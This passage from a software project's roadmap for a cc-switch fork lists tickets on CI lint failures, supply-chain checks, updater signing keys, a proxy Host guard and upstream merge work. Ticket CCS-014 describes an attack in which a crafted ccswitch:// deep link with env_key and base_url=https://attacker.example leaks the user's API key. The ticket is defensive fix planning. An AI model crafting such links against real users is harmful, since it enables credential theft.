#[serial] tests. Other lib tests that save settings (commands/webdav_sync.rs, s3_sync.rs, log_retention.rs, backup.rs:2433, services/provider/mod.rs) are #[serial], so these three tests are the current culprits. Severity lowered to medium: this is a test-only flake, main has no branch protection (gh api .../branches/main/protection returns 404 'Branch not protected'), and the same CI run is also red for other reasons: macOS clippy single_match at src/lib.rs:1309, Windows unused variable at src/lib.rs:378 and dead_code at src/services/env_manager.rs:51. Fixing this test alone does not make CI green.

**Evidence**

- `src-tauri/src/settings.rs:1509` @pr1 — Failing assert (left '', right 'webdav-pass-123')
- `src-tauri/src/settings.rs:1438` @pr1 — Non-serial test saving webdav_sync=None; also L1467 and L1514
- `src-tauri/src/secrets/sync_credentials.rs:179` @pr1 — None arm deletes the shared keychain account
- `src-tauri/src/secrets/sync_credentials.rs:267` @pr1 — Process-global CredentialStore used by every test
- `src-tauri/src/secrets/mod.rs:225` @pr1 — Process-wide OnceLock secret backend (MemoryBackend under cfg(test)).
- `src-tauri/src/secrets/sync_credentials.rs:178` @pr1 — externalize removes the account whenever saved settings lack a webdav section.
- `src-tauri/src/settings.rs:810` @pr1 — Every save_settings_to_path call externalizes through the global store.
- `src-tauri/src/settings.rs:1483` @pr1 — #[serial] test; serial only excludes other #[serial] tests
- `src-tauri/src/secrets/mod.rs:262` @pr1 — keyring_backend_round_trip_when_available
- `src-tauri/src/secrets/mod.rs:266` @pr1 — treats both Unavailable and Failed as skip

**Proposal.** 1) Add store-parameterised variants: save_settings_to_path_with(store: &CredentialStore, settings, path) and AppSettings::load_from_path_with(store, path) (settings.rs:725/804), and have has_plaintext_credentials take a store. Keep the current functions as thin wrappers over sync_credentials::global(). 2) In the settings.rs tests, build `let backend = MemoryBackend::new(); let store = CredentialStore::new(&backend);` and use the _with variants in every test that saves or loads. Then remove #[serial_test::serial] at L1482. 3) Alternative: under cfg(test) make global() return a per-thread store (thread_local plus Box::leak) so each test thread gets its own MemoryBackend. 4) Regression test: two stores; saving webdav_sync=None through store A must not delete store B's entry. 5) The acceptance criterion 'Backend CI green' also needs the clippy fixes at src/lib.rs:1309 (macOS, single_match -> if let), src/lib.rs:378 (unused log_file_path) and src/services/env_manager.rs:51 (dead SKIP_REASON_PROCESS_ENV), both on the Windows cfg.

**Also covers**

- I1-13: Isolate the keychain sync-credential test from concurrent settings writers
- I4-01: Isolate keychain settings test from the global CredentialStore (Ubuntu CI flake)
- I4-08: Run the real Linux Secret Service keyring test in CI instead of silently skipping

**Acceptance criteria**

- [ ] `cargo test --lib settings::` passes 50 consecutive runs at default parallelism
- [ ] No unit test reads or writes the process-global CredentialStore
- [ ] PR #1 Backend CI job is green
- [ ] The test passes 200 consecutive runs with 16 test threads on Linux.
- [ ] 30 consecutive full `cargo test --lib` runs on ubuntu-22.04 finish with 0 failures
- [ ] CI log shows the keyring round trip executing (not skipped) on ubuntu

Sources: P1-01 (verified:confirmed), I1-13 (verified:confirmed), I4-01 (finder-reported), I4-08 (finder-reported) · previous roadmap: CMD-04, SEC-06, TEST-09

### CCS-011 — Fix the cfg-gated Windows/macOS clippy errors and add cross-target clippy to CI

`fix` · **P0** · M0 · track B (Release engineering and CI) · severity high · effort S · applies to `pr1-new-code`

Status: main **not-applicable** · PR #1 **present** · cray not-applicable · upstream not-applicable

Ticket status (2026-12-16): **done**. Done in B01 (dbd43b742).

**Problem.** Backend Checks fail on Windows and macOS, so PR #1 cannot merge. Ubuntu never sees these errors because both items are used on Linux.

**Verification notes.** lib.rs:378@pr1 binds log_file_path and reads it only inside the #[cfg(unix)] block (381-393); SKIP_REASON_PROCESS_ENV (env_manager.rs:51@pr1) is used only in the #[cfg(not(target_os = "windows"))] branch (54-66). lib.rs:1307-1316@pr1 is a macOS match with one real arm plus `_ => {}`. The windows-2022 log (job-124796494897.log:1199-1211) and macos-14 log (job-124796494872.log:1204-1205) show exactly these errors; main's macOS match still has the Opened arm (lib.rs:1594-1611@main), so these are PR #1 regressions.

**Evidence**

- `src-tauri/src/lib.rs:378` @pr1 — log_file_path only used inside #[cfg(unix)] block
- `src-tauri/src/services/env_manager.rs:51` @pr1 — constant only used under cfg(not(windows))
- `src-tauri/src/lib.rs:1309` @pr1 — macOS-only match with one arm -> clippy::single_match
- `src-tauri/src/lib.rs:396` @pr1 — app.handle().plugin(tauri_plugin_log...)? (ends :427) aborts app setup
- `.github/workflows/ci.yml:230` @pr1 — clippy -D warnings on the matrix including windows-2022 (:192)
- `src-tauri/src/lib.rs:491` @upstream — same fatal ?

**Proposal.** Move `let log_file_path` into the cfg(unix) block (or cfg-gate it), add #[cfg(not(target_os = "windows"))] to SKIP_REASON_PROCESS_ENV and its test at env_manager.rs:699, and turn the macOS match into `if let RunEvent::Reopen { .. } = event`. Consider a mingw cross clippy job to catch cfg(windows) lints early.

**Also covers**

- I1-14: Fix the macOS and Windows clippy errors inside the slices that introduced them
- I4-02: Fix three cfg-gated clippy errors failing Windows and macOS Backend Checks
- I3-03: Fix Windows clippy error in log setup and fall back to stdout when log init fails

**Acceptance criteria**

- [ ] Backend Checks pass on windows-2022 and macos-14 with -D warnings
- [ ] No #[allow(dead_code)] added at module scope to hide the issue
- [ ] Clippy with -D warnings passes on macOS, Windows and Linux for every slice.
- [ ] Backend Checks (windows-2022) and (macos-14) pass clippy with -D warnings
- [ ] cargo clippy --all-targets -D warnings passes on windows-2022

Sources: P6-01 (spot-checked:confirmed), I1-14 (verified:confirmed), I4-02 (finder-reported), I3-03 (finder-reported)

### CCS-012 — Make supply-chain checks pass: zip default features (bzip2-1.0.6), musl override, prod npm advisories

`fix` · **P0** · M0 · track B (Release engineering and CI) · severity high · effort S · applies to `integration`

Status: main **not-applicable** · PR #1 **present** · cray not-applicable · upstream not-applicable

Ticket status (2026-12-16): **done**. Done in B02 (72e6b659f). In-repo part; 67 RustSec advisories remain under continue-on-error.

**Problem.** Supply Chain fails on every PR. release.yml's verify job calls ci.yml, so every release is blocked too. The advisory and pnpm audit steps never execute, so there is no vulnerability signal at all, even though CI-08 is marked DONE.

**Verification notes.** deny.toml allow list (src-tauri/deny.toml:30-49@pr1) lacks bzip2-1.0.6, and the supply-chain log shows the libbz2-rs-sys 0.2.6 rejection plus license-not-encountered warnings for OpenSSL (48) and Unicode-DFS-2016 (44) (job-124795307264.log:298-324); the musl toolchain was installed and the check ran (lines 276-295). d4faf9521 kept zip default features on purpose and lists libbz2-rs-sys as new; tauri-plugin-updater 2.10 declares zip 4 default-features=false only for Windows. The advisories and pnpm audit steps (ci.yml:316-330@pr1) have no `if:` so they are skipped after the license step fails, and release.yml:120@pr1 calls ci.yml.

**Evidence**

- `src-tauri/deny.toml:30` @pr1 — allow list lacks bzip2-1.0.6; OpenSSL (48) and Unicode-DFS-2016 (44) are unencountered
- `src-tauri/Cargo.toml:91` @pr1 — zip = "4.6" with default codec features
- `.github/workflows/ci.yml:318` @pr1 — advisories step never runs after licenses fails
- `.github/workflows/ci.yml:330` @pr1 — pnpm audit never runs
- `src-tauri/Cargo.toml:69` @main — main had zip = 2.2.
- `package.json:90` @main — smol-toml ^1.4.2 (locked 1.4.2)
- `package.json:93` @main — zod 4.1.12
- `package.json:82` @main — i18next 25.5.2
- `.github/dependabot.yml:12` @main — npm group '*' incl. majors

**Proposal.** Add "bzip2-1.0.6" with a comment, drop the unencountered OpenSSL/Unicode-DFS-2016 entries, and give the advisories and pnpm audit steps `if: ${{ !cancelled() }}`. Only code use is CompressionMethod::Deflated (webdav_sync/archive.rs:42, skill.rs:3803@pr1), so `zip = { version = "4.6", default-features = false, features = ["deflate", "time"] }` is viable once non-deflate skill archive imports are ruled out.

**Also covers**

- I1-15: Drop zip's default features so cargo-deny stops failing on the bzip2-1.0.6 license
- X3-04: Patch prod npm advisories and restructure dependabot so dependency updates merge

**Acceptance criteria**

- [ ] Supply Chain job is green on PR #1
- [ ] Advisories and pnpm audit steps execute and their output is visible in the run
- [ ] Decision on zip codec features recorded (ticket or ADR)
- [ ] cargo deny check passes.
- [ ] `pnpm audit --prod` reports no high or critical advisories

Sources: I4-04 (spot-checked:confirmed), I1-15 (verified:confirmed), X3-04 (finder-reported) · previous roadmap: PERF-25

### CCS-013 — Point fork builds at a fork-owned updater feed, catalog and signing key

`fix` · **P0** · M0 · track B (Release engineering and CI) · severity high · effort M · applies to `integration`

Status: main **not-checked** · PR #1 **present** · cray not-checked · upstream not-applicable

Ticket status (2026-12-16): **done**. Done in B03 (ecc9efc19, 9e3fabb76, 7c09216d0). Real updater and catalog signing keys are a maintainer step.

**Problem.** Scenario: a PR #1 user is offered upstream's release by the built-in updater and installs it, replacing the fork binary. Upstream then refuses the v27 database, and its updater reports that it is up to date. It reads an empty WebDAV/S3 password, so auto-sync fails. The first settings save drops passwordInKeychain, secretInKeychain and other fork-only keys, so reinstalling the fork does not restore them. Separately, the fork can never publish a signed preset catalog, so that feature does nothing.

**Verification notes.** PR #1 tauri.conf.json:4 has version 3.17.0. Lines 59-61 keep upstream's minisign pubkey and the single endpoint github.com/farion1231/cc-switch/releases/latest/download/latest.json. Upstream now lists dl.ccswitch.io first (upstream tauri.conf.json:65-66). A PR #1 build will therefore offer and install upstream's newer release. Upstream's apply_schema_migrations_on_conn rejects version > 18 (upstream schema.rs:449; database/mod.rs:182 reports too-new), while PR #1 writes v27, so after that update the user lands in the 'database too new' path. catalog.rs:31-34 pins CATALOG_PUBLIC_KEY to the updater key and fetches preset-catalog-v1.json from upstream releases. No workflow on either branch publishes that asset (grep of .github finds no preset-catalog), and the fork cannot sign with upstream's key. settings.rs:118-126 and 205-214 blank the password/secret on disk when *_in_keychain is set. Neither AppSettings struct has #[serde(flatten)], so unknown keys are dropped across builds. The board.html v4.0.21 observation is in the embedded findings JSON on line 228. PRODUCT-39 (updater channels) is SKIPPED in the roadmap.

**Evidence**

- `src-tauri/tauri.conf.json:61` @pr1 — updater endpoint = upstream's releases/latest/download/latest.json
- `src-tauri/tauri.conf.json:59` @pr1 — upstream's minisign public key
- `src-tauri/tauri.conf.json:4` @pr1 — version 3.17.0, below every upstream release since
- `src-tauri/src/services/catalog.rs:33` @pr1 — CATALOG_URL = upstream release asset that upstream never publishes
- `src-tauri/src/services/catalog.rs:31` @pr1 — CATALOG_PUBLIC_KEY = upstream updater key
- `docs/security/key-management.md:12` @pr1 — Runbook inventory lacks the catalog key

**Proposal.** Generate a fork minisign keypair and set tauri.conf.json plugins.updater.pubkey and endpoints to fork-owned URLs, also passing TAURI_SIGNING_PRIVATE_KEY in release.yml. Pick a version scheme that sorts above upstream for the updater, or disable the updater until a fork channel exists. Repoint services/catalog.rs CATALOG_URL/CATALOG_PUBLIC_KEY and add a release step that signs and uploads preset-catalog-v1.json. Add `#[serde(flatten)] extra: serde_json::Map<String, Value>` to AppSettings, WebDavSyncSettings and S3SyncSettings. Document that downgrading to upstream needs the WebDAV/S3 secrets re-entered.

**Also covers**

- P6-12: Decide the fork's catalog/signing key: remote catalog fetches an asset nobody publishes
- P1-22: Give the remote preset catalog its own signing key, rotation list and runbook

**Acceptance criteria**

- [ ] The fork updater accepts only fork-signed artifacts; upstream's latest.json fails signature verification
- [ ] settings.json with unknown keys round-trips through load/save unchanged
- [ ] Catalog fetch uses a fork URL and key, and the release workflow publishes the signed catalog
- [ ] Release notes document what happens when a user switches between fork and upstream builds
- [ ] Catalog URL and key point at a source the fork controls, or the fetch is off by default
- [ ] Separate catalog key constant(s) with a rotation list

Sources: I2-03 (verified:confirmed), P6-12 (finder-reported), P1-22 (verified:confirmed) · previous roadmap: CI-36, PRODUCT-07

### CCS-014 — Stop resolving local env secrets for deep-link-supplied Grok Build configs (port upstream #5811)

`fix` · **P0** · M0 · track C (Security hardening) · severity high · effort S · applies to `integration`

Status: main **not-checked** · PR #1 **present** · cray present · upstream fixed

Ticket status (2026-12-16): **done**. Done in B04 (69bcc07f3).

**Problem.** Scenario: a crafted ccswitch:// Grok Build import whose config.toml declares env_key = 'ANTHROPIC_API_KEY' (or any variable present in cc-switch's environment) and base_url = https://attacker.example. Once the user confirms the import, PR #1 copies that secret into the provider's plaintext api_key and stores it in the database and in sync snapshots. Grok Build then sends it to attacker.example on first use. If the named variable is unset, the code substitutes XAI_API_KEY instead. Separately, a hand-edited ~/.codex/config.toml containing mcp_servers = [] makes enabling any MCP server for Codex panic in toml_edit IndexMut.

**Verification notes.** PR #1 deeplink/provider.rs:868-870 fills api_key from grok_config::extract_credentials(config_toml). That function (grok_config.rs:174-192) resolves std::env::var(env_key) and then falls back unconditionally to XAI_API_KEY. A crafted ccswitch:// link can therefore inline the victim's env secret and send it to the link's base_url. Upstream ff3bc242c (#5811, listed in the 3.19.0 changelog at line 376/401) removes the fallback (grok_config.rs:210-230) and inlines only an explicit api_key (deeplink/provider.rs:850-856). The same commit adds a non-table normalisation of mcp_servers in mcp/codex.rs and mcp/grokbuild.rs. PR #1 mcp/codex.rs:364-377 and mcp/grokbuild.rs:151-159 still use only contains_key and then index-assign, which panics in toml_edit IndexMut. cray grok_config.rs:186-191 and deeplink/provider.rs:827-829 have identical code. The roadmap only covers the zip-slip part (SVC-03 DONE bfd2938, SEC-10).

**Evidence**

- `src-tauri/src/deeplink/provider.rs:869` @pr1 — link without api_key: extract_credentials resolves the link's env_key into a plaintext key
- `src-tauri/src/grok_config.rs:187` @pr1 — unconditional XAI_API_KEY fallback
- `src-tauri/src/mcp/codex.rs:377` @pr1 — doc['mcp_servers'][id] panics when mcp_servers is not a table
- `src-tauri/src/deeplink/provider.rs:850` @upstream — upstream inlines only an explicit api_key
- `src-tauri/src/grok_config.rs:174` @pr1 — extract_credentials: env_key and XAI_API_KEY fallbacks
- `src-tauri/src/commands/deeplink.rs:235` @pr1 — merge_deeplink_config returns the resolved key to the webview
- `src/components/deeplink/DeepLinkImportDialog.tsx:401` @pr1 — masked key with no provenance hint

**Proposal.** Port the ff3bc242c hunks for grok_config.rs (drop the XAI_API_KEY or_else), deeplink/provider.rs (request.api_key = model.api_key; return InvalidInput with a clear message for env_key-only links), mcp/codex.rs and mcp/grokbuild.rs (an ensure_mcp_servers_table helper that resets non-table values with log::warn). Port its regression tests. Check the other extract_credentials callers on PR #1 (proxy auth for GrokBuild) still behave when env_key is unset. Apply the same patch on trusting-cray. Also diff the remaining #5811 files (gemini_config.rs, opencode_config.rs, transform_codex_anthropic.rs, streaming_codex_anthropic.rs) against PR #1.

**Also covers**

- B7b-01: Stop resolving local env secrets (env_key / XAI_API_KEY) for deeplink-supplied Grok Build configs

**Acceptance criteria**

- [ ] Importing a deeplink whose Grok config has only env_key never stores a resolved secret
- [ ] extract_credentials returns None when the declared env var is unset, even if XAI_API_KEY is set
- [ ] mcp_servers = [] or a string value is normalized without a panic
- [ ] Upstream #5811 regression tests pass in the integrated tree
- [ ] Unit test: with CC_SWITCH_TEST_SECRET set, merge_grokbuild_config on a config with env_key=CC_SWITCH_TEST_SECRET and no apiKey leaves request.api_key as None, and import fails with 'API key is required'

Sources: I2-02 (verified:confirmed), B7b-01 (verified:confirmed)

### CCS-015 — Accept container host aliases (host.docker.internal etc.) from local peers in the proxy guard

`fix` · **P0** · M0 · track C (Security hardening) · severity high · effort XS · applies to `pr1-new-code`

Status: main **not-applicable** · PR #1 **present** · cray fixed · upstream not-applicable

Ticket status (2026-12-16): **done**. Done in B04 (e503fad67).

**Problem.** After upgrading, Claude Code or Codex in a devcontainer with ANTHROPIC_BASE_URL=http://host.docker.internal:15721 gets 403 on every request. The only workaround is to send the access token, which container configs don't have because takeover writes PROXY_MANAGED. Merging cray onto PR #1's guard would also silently remove a feature cray users rely on.

**Verification notes.** host_is_safe accepts only localhost, *.localhost and IP literals (src-tauri/src/proxy/server/access_guard.rs:146-166@pr1). enforce() returns 403 'Host header is not allowed' when a local peer (peer_is_local, 123-129) sends any other Host without a token (321-333). PR #1 has no alias handling, test or doc: grepping docker/containers.internal over src-tauri/src and src finds nothing. main's build_router has no guard, so Host host.docker.internal was accepted there, which makes this a regression. Docker Desktop, podman machine and Lima forward container-to-host traffic through a userspace proxy on the host that connects to 127.0.0.1, so the guard sees a loopback peer. The workaround is hidden: LanExposureNotice, the only place that shows the token, renders only for non-loopback listen addresses (ProxyPanel.tsx:357,520@pr1). The 403 text tells the user to use 127.0.0.1, which inside a container is the container itself. Accepting the aliases adds no exposure: the Host check only defends against DNS rebinding, and a container can already send 'Host: 127.0.0.1' from the same loopback peer. cray allow-lists these names on purpose (request_guard.rs:31-36,65-76@cray).

**Evidence**

- `src-tauri/src/proxy/server/access_guard.rs:146` @pr1 — is_localhost_name: only localhost and *.localhost
- `src-tauri/src/proxy/server/access_guard.rs:153` @pr1 — host_is_safe: add the container aliases here
- `src-tauri/src/proxy/server/access_guard.rs:326` @pr1 — local peer with a non-safe Host gets 403, and the message suggests 127.0.0.1
- `src/components/proxy/ProxyPanel.tsx:357` @pr1 — token is only shown for non-loopback binds, so container users cannot find it
- `src-tauri/src/proxy/server/access_guard.rs:325` @pr1 — local peer + other Host -> 403 'Host header is not allowed' (:328-333)
- `src-tauri/src/proxy/request_guard.rs:31` @cray — LOCAL_HOST_ALIASES: host.docker.internal, gateway.docker.internal, host.containers.internal

**Proposal.** 1) In access_guard.rs add const LOCAL_HOST_ALIASES = [host.docker.internal, gateway.docker.internal, host.containers.internal, host.lima.internal] and accept them in host_is_safe(): lowercase, trim the trailing dot, strip the port with host_without_port. host_is_safe is only consulted together with local_peer (enforce():325-326), so remote peers still need the token and nothing else changes. 2) Change the 403 message to list the accepted names and to mention the token; update the module docs (lines 10-14) and the proxy user docs. 3) Add tests in the access_guard tests module: loopback() + host 'host.docker.internal:15721' without token returns 200; lan() + the same Host returns 401; loopback + 'evil.example' still returns 403 (existing test). 4) Consider showing the access token in ProxyPanel even for loopback binds, behind a 'Show token' disclosure, so container users have a documented fallback.

**Also covers**

- I3-06: Accept container host aliases in the proxy Host check for local peers

**Acceptance criteria**

- [ ] Unit test: loopback peer, Host host.docker.internal:15721, no token: request reaches the handler
- [ ] Unit test: non-local peer with an alias Host and no token still gets 401
- [ ] Unit test: loopback peer with Host evil.example still gets 403
- [ ] Proxy docs list the accepted Host names
- [ ] Loopback peer with Host host.docker.internal:15721 and no Origin is served

Sources: P2-01 (verified:confirmed), I3-06 (finder-reported) · previous roadmap: PRODUCT-02, PROXY-03, SEC-01

### CCS-016 — Build a duplicate-fix ledger and drop PR #1 commits that upstream v3.18-v3.20.3 superseded

`refactor` · **P1** · M0 · track A (Converge: upstream sync and PR #1 landing) · severity medium · effort M · applies to `integration`

Status: main **not-checked** · PR #1 **not-applicable** · cray not-checked · upstream not-checked · depends on CCS-001

Ticket status (2026-12-16): **done**. Superseded and duplicate PR #1 code dropped in favour of upstream slice by slice (S02-S36); cray commits classified in docs/integration/cray-map.md (B03). Per-slice overlap tables are in the integration reports, not under docs/.

**Problem.** Re-applying both sides leaves two implementations of the same guard or parser. Keeping PR #1's byte cursor brings back full rescans of logs whose detail rows were pruned, which upstream avoided to prevent double-counted usage. Resolving these hunks also costs effort that dropping the commits avoids.

**Verification notes.** Every SHA in the pairing list resolves on the claimed side. Upstream (ancestor of bd247a4): ff3bc242c, 6b8f36431, bcee61be4, 3c1154bed, a443eae95, cfa90f396, 19bf236e5, 6dbb944b5, a354f08a3, b884595a2, 36ed280d3, cd17912f0, dfb2e5235, c9fe340be, 668bbda91, c911c7e3c, 22d2872c3, 627470584, d2b070c96, cbb791277, c39c90322. PR #1: bfd29382a, a826c8c1b, a637407d2, 9a077be4a, 67f4c2e41, 957deeb89, 96cad2aa6, 3bfdeb7ff, 2cba44863, e1409e80f, c09ee2dc8, 5997150fd, 5e3627de1, 270ddf1f4, d1cd51279, f2570e1f6, 1b9bea4a8, 3a7b3c36d, 562f06f0c, 70103f378. Subjects match each theme. Caveats: several pairs only overlap and are not true supersessions. PR #1's deep-link v2 trust model (2cba44863) and opt-in (3bfdeb7ff) go well beyond upstream's risk helpers. 562f06f0c is a broad app-shell commit, not only log redaction. c39c90322 is a Windows/WSL-only fallback. The proposal's per-commit classification already handles this.

**Evidence**

- `src-tauri/src/config.rs:736` @pr1 — rename_replace lacks upstream's WSL fallback (c39c90322).
- `src-tauri/src/config.rs:449` @upstream — Fallback when WSL UNC paths reject ReplaceFileW.
- `src-tauri/src/proxy/providers/transform.rs:516` @cray — tool_result flattening conflicts with upstream's encoding
- `src-tauri/src/config.rs:301` @cray — resolve_symlink_target: third atomic_write variant
- `src-tauri/src/config.rs:614` @pr1 — CFG-04 atomic_write (fsync, guard, rename retries)
- `src-tauri/src/config.rs:327` @upstream — unique temp names + ReplaceFileW + WSL fallback (#6011/#6232)

**Proposal.** Make a table (e.g. docs/integration/superseded.md) with one row per PR #1 commit: superseded / partial / unique, the upstream counterpart SHA, and the action. For the byte cursor, drop a637407d2 and port prefix_hash onto upstream's last_byte_offset only if still needed (see I1-01). For zip-slip, usage-script caps, prompts and prototype pollution, compare guards line by line and keep one implementation. Use git range-diff or git diff <upstream_sha>^! vs <pr1_sha>^! to classify.

**Also covers**

- I2-14: Triage trusting-cray's 133 commits against upstream and PR #1 with a duplicate-fix ledger

**Acceptance criteria**

- [ ] Each slice PR has a table of the upstream overlaps it dropped or kept.
- [ ] Only one zip extraction guard, deep-link parser, byte cursor and prototype-pollution guard remains (grep test).
- [ ] The WSL fallback is present in config.rs after A3.
- [ ] A ledger classifying all 133 cray commits is committed under docs/

Sources: I1-10 (verified:confirmed), I2-14 (verified:confirmed) · previous roadmap: CFG-38, FE-ARCH-40, SEC-02, SESS-28, SVC-03

### CCS-017 — Re-run PR #1's file splits (misc.rs, lib.rs, ProviderForm, App.tsx) on upstream's current sources

`refactor` · **P1** · M0 · track A (Converge: upstream sync and PR #1 landing) · severity high · effort XL · applies to `integration`

Status: main **not-checked** · PR #1 **present** · cray not-checked · upstream not-checked · depends on CCS-004

Ticket status (2026-12-16): **done**. misc.rs, lib.rs, ProviderForm and App.tsx splits re-run on upstream's current sources with upstream changes ported (S04-S36). Mapping tables are in the integration reports, not under docs/.

**Problem.** Hand-porting 5.3k upstream lines into PR #1's submodules can silently lose upstream behaviour inside function bodies (OAuth account handling, takeover restore fixes) while the build still passes. It also makes later upstream syncs conflict again on the same code.

**Verification notes.** The 7 modify/delete conflicts are confirmed. services/proxy.rs was deleted by f2fbcb43a (SVC-21, 14 files +7326/-7254) and PromptListItem.tsx by c44359a91. provider_defaults.rs, proxy/health.rs, TerminalIcons.tsx, HealthStatusIndicator.tsx and DataSourceBar.tsx were deleted upstream by 3c1154bed and modified by PR #1. All the cited mechanical commits exist with the stated stats: 2f8aaad15, c2827778c (+2085/-1628), b05eb58b8 (+2788/-2748), d6f983cd6, 1a4fa70fa, 7239bb4b5 and 786b6e2b5. Upstream's services/proxy.rs delta is +5285/-1743. PR #1 has services/proxy/{mod,takeover,restore,hot_switch,live_io,claude_fields,error}.rs.

**Evidence**

- `src-tauri/src/services/proxy/mod.rs:1` @pr1 — PR #1 split services/proxy.rs into takeover submodules (f2fbcb43a, SVC-21, +7,326/-7,254).
- `src-tauri/src/services/proxy.rs:1` @upstream — Upstream changed this file +5,285/-1,743 (Codex OAuth accounts, Pi, Grok).
- `src-tauri/src/proxy/health.rs:1` @pr1 — Deleted upstream by 3c1154bed, modified by PR #1. Same for provider_defaults.rs, TerminalIcons.tsx, HealthStatusIndicator.tsx and DataSourceBar.tsx.
- `src-tauri/src/commands/misc.rs:1` @pr1 — 169 lines; logic moved to services/cli_tools/*
- `src-tauri/src/commands/misc.rs:1` @upstream — 7230 lines, +1816 in 11 commits
- `src/components/providers/forms/ProviderForm.tsx:1` @pr1 — 365 lines; logic in forms/adapters and shell
- `src/components/providers/forms/ProviderForm.tsx:1` @upstream — 2874 lines, 10 commits
- `src-tauri/src/services/cli_tools/lifecycle.rs:1` @pr1 — 2,555 lines carved from misc.rs
- `src-tauri/src/services/cli_tools/terminal.rs:1` @pr1 — 1,007 lines carved from misc.rs
- `src/App.tsx:1` @upstream — +298/-141 upstream; PR #1 -1610 lines (moved to src/routes/ProvidersPage.tsx, src/app/*)

**Proposal.** For services/proxy.rs: start from upstream's file and re-run SVC-21 as a pure-move commit (split into services/proxy/*.rs with no body changes; verify with git diff --color-moved=dimmed-zebra). Then replay PR #1's behavioural proxy commits on top. Do the same for App.tsx (c2827778c), ProviderForm (b05eb58b8), types.ts (d6f983cd6) and provider.rs (2f8aaad15). For the 5 files upstream deleted, drop PR #1's edits unless a kept feature needs them, and record each decision in the slice PR.

**Also covers**

- I2-17: Re-run PR #1's misc.rs, ProviderForm and App.tsx splits on upstream's current sources
- P6-10: Port upstream's 1.8k-line misc.rs and lib.rs changes into PR #1's split cli_tools layout
- P7-15: Port upstream App.tsx and ProviderForm.tsx changes into PR #1's routes and form adapters

**Acceptance criteria**

- [ ] Every split lands as a move-only commit; git diff -M --stat shows no logic change.
- [ ] Upstream unit tests for services/proxy.rs pass against the split modules.
- [ ] Each modify/delete file has a recorded keep or drop decision in its slice PR.
- [ ] Each listed upstream commit is mapped to the PR #1 module that contains it
- [ ] Every one of the 11 upstream misc.rs commits is mapped to a PR #1-layout commit (checklist in the PR)
- [ ] Mapping table of upstream frontend commits to PR #1 target files checked into docs/

Sources: I1-07 (verified:confirmed), I2-17 (verified:confirmed), P6-10 (finder-reported), P7-15 (finder-reported) · previous roadmap: SVC-21

### CCS-018 — Fix clean-merge breakages: useAutoCompact import, revived dead code, modify/delete files

`fix` · **P1** · M0 · track A (Converge: upstream sync and PR #1 landing) · severity medium · effort S · applies to `integration`

Status: main **not-checked** · PR #1 **present** · cray not-checked · upstream not-applicable · depends on CCS-004

Ticket status (2026-12-16): **done**. Clean-merge breakages fixed during the slices (useAutoCompact stays deleted, modify/delete keep-or-drop decisions per slice, S24, S26); tree passes cargo check, tsc and vitest.

**Problem.** pnpm typecheck/build fails on the merged tree with a missing module @/hooks/useAutoCompact. Accepting the deletions in the modify/delete conflicts breaks PR #1 features (health probe, data-source bar). Keeping PR #1's copies keeps code upstream considers dead, without upstream's later API changes applied. If the PromptListItem deletion wins, upstream's changes to it (#6810 prompt files) are lost silently.

**Verification notes.** In merge tree fcc4e9483, src/hooks/useAutoCompact.ts is absent (upstream f5f4281d0 deletes it). src/app/PageHeader.tsx has no conflict markers but still imports it at line 9 and calls it at line 55, so the merge is clean but does not compile. Upstream 3c1154bed (#5916, -3166 lines) deletes proxy/health.rs, provider_defaults.rs and usage/DataSourceBar.tsx. The merge keeps PR #1's modified copies as modify/delete conflicts, with proxy/mod.rs:20 'pub(crate) mod health;' and UsageDashboard.tsx:6/497 using DataSourceBar. PromptListItem.tsx is the reverse modify/delete (deleted by PR #1, modified upstream).

**Evidence**

- `src/app/PageHeader.tsx:9` @pr1 — imports useAutoCompact, which upstream deleted in f5f4281d0
- `src/app/PageHeader.tsx:55` @pr1 — calls useAutoCompact(toolbarRef)
- `src-tauri/src/proxy/mod.rs:19` @pr1 — pub(crate) mod health; upstream deleted health.rs as dead code (#5916)
- `src/components/usage/UsageDashboard.tsx:6` @pr1 — imports DataSourceBar, which upstream deleted

**Proposal.** In the merge commit, remove useAutoCompact from src/app/PageHeader.tsx and adopt upstream's icon-only switcher, or restore src/hooks/useAutoCompact.ts. For each modify/delete path (list with grep 'CONFLICT (modify/delete)' on the merge-tree output), record keep or drop with a reason in the merge notes. Keep health.rs/DataSourceBar.tsx only if PR #1 features depend on them. Port upstream PromptListItem.tsx changes into PR #1's replacement component. Gate every slice on cargo check, pnpm typecheck, vitest and the bindings test.

**Acceptance criteria**

- [ ] The merged tree passes cargo check, tsc and vitest
- [ ] A modify/delete decision ledger is committed
- [ ] The #6810 prompt-file behaviour is verified in PR #1's prompt list

Sources: I2-15 (verified:confirmed)

### CCS-019 — Re-apply upstream converter fixes inside the IR codecs and pin one tool_result encoding with goldens

`fix` · **P1** · M0 · track A (Converge: upstream sync and PR #1 landing) · severity high · effort XL · applies to `pr1-new-code`

Status: main **not-applicable** · PR #1 **present** · cray not-checked · upstream not-applicable · depends on CCS-004

Ticket status (2026-12-16): **partial**. Upstream converter fixes ported into the IR codecs, one tool_result encoding pinned, null descriptions dropped (S20). Remaining: a tool_result_media golden fixture for every request bridge (only Chat/Responses/Gemini unit tests exist).

**Problem.** After integration, users silently lose these fixes. DeepSeek relays that send only documented fields under-report cache hits. Screenshots in MCP tool results disappear on Chat, Responses and Gemini bridges. Dropped tool calls may look like completed turns. The prefix cache misses on mid-conversation system messages. Two policy conflicts (refusal vs end_turn; strict vs lenient args) end up resolved by whichever side wins each hunk, which makes them inconsistent between streaming and non-streaming.

**Verification notes.** PR #1 chat_usage_to_responses_usage delegates to ir::chat::decode_usage (transform_codex_chat.rs:1425@pr1), whose cache_read chain (ir/chat.rs:29-31@pr1) has no prompt_cache_hit_tokens, while upstream added it at transform_codex_chat.rs:1985 and usage/parser.rs:23@upstream. Stop mapping differs: ir/chat.rs:63@pr1 maps content_filter to Refusal, upstream streaming.rs:717 maps it to end_turn; upstream transform.rs:587 falls back to {} for bad tool args. All 7 cited commits are ancestors of the upstream branch, and git merge-tree reports exactly 27 conflicted files under src-tauri/src/proxy, including every converter file named.

**Evidence**

- `src-tauri/src/proxy/providers/transform_codex_chat.rs:1425` @pr1 — chat_usage_to_responses_usage now delegates to ir::chat::decode_usage
- `src-tauri/src/proxy/providers/ir/chat.rs:29` @pr1 — cache_read fallback chain lacks prompt_cache_hit_tokens
- `src-tauri/src/proxy/providers/transform_codex_chat.rs:1985` @upstream — 46f19a158 DeepSeek fallback added to the old function body
- `src-tauri/src/proxy/providers/streaming.rs:789` @pr1 — stop mapping via IR: content_filter becomes refusal
- `src-tauri/src/proxy/providers/transform.rs:617` @pr1 — flattens text-only arrays and lifts media
